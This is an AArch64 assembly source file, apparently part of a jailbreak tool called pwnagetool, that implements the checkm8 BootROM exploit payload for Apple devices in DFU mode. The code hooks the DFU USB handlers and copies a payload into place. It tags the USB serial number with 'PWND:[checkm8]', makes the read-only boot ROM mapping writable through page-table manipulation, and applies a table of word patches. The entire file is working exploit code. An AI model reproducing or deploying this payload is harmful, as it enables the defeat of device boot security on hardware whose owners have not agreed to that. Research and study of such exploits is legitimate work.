/* Copyright 2023 0x7ff
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 * http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 *
 * Modified for pwnagetool.
 */
.text
.align 2

.pool
.set payload_dest,                        0x7FFFFFF0
.set dfu_handle_bus_reset,                0x7FFFFFF1
.set dfu_handle_request,                  0x7FFFFFF2
.set payload_off,                         0x7FFFFFF3
.set payload_sz,                          0x7FFFFFF4
.set memcpy_addr,                         0x7FFFFFF5
.set gUSBSerialNumber,                    0x7FFFFFF6
.set usb_create_string_descriptor,        0x7FFFFFF7
.set usb_serial_number_string_descriptor, 0x7FFFFFF8
.set ttbr0_vrom_addr,                     0x7FFFFFF9
.set patch_addr,                          0x7FFFFFFA
.set patch_count,                         0x7FFFFFFB

.global _main
_main:
	stp x29, x30, [sp, #-0x10]!
	ldr x0, =payload_dest
	ldr x2, =dfu_handle_bus_reset
	str xzr, [x2]
	ldr x2, =dfu_handle_request
	add x1, x0, #0xC
	str x1, [x2]
	adr x1, _main
	ldr x2, =payload_off
	add x1, x1, x2
	ldr x2, =payload_sz
	ldr x3, =memcpy_addr
	blr x3
	ldr x0, =gUSBSerialNumber
_find_zero_loop:
	add x0, x0, #1
	ldrb w1, [x0]
	cbnz w1, _find_zero_loop
	adr x1, PWND_STR
	ldp x2, x3, [x1]
	stp x2, x3, [x0]
	ldr x0, =gUSBSerialNumber
	ldr x1, =usb_create_string_descriptor
	blr x1
	ldr x1, =usb_serial_number_string_descriptor
	strb w0, [x1]
	ldr x0, =ttbr0_vrom_addr
	ldr x1, [x0]
	bic x1, x1, #0xC0
	str x1, [x0]
	dsb sy
	tlbi alle3
	dsb sy
	isb
	mov w2, #0xD2800000
	ldr x3, =patch_addr
	str w2, [x3]
	/* pwnagetool: (addr, value) word patches appended after the literal pool,
	 * written while the VROM mapping is writable. Keeps x0/x1. */
	ldr x4, =patch_count
	adr x5, PATCH_TBL
_patch_loop:
	cbz x4, _patch_done
	ldp x6, x7, [x5], #16
	str w7, [x6]
	dc cvau, x6
	sub x4, x4, #1
	b _patch_loop
_patch_done:
	dsb ish
	ic iallu
	dsb ish
	isb
	orr x1, x1, #0x80
	str x1, [x0]
	dsb sy
	tlbi alle3
	dsb sy
	isb
	ldp x29, x30, [sp], #0x10
	ret

.align 3
PWND_STR:
.asciz " PWND:[checkm8]"
.ltorg
PATCH_TBL:
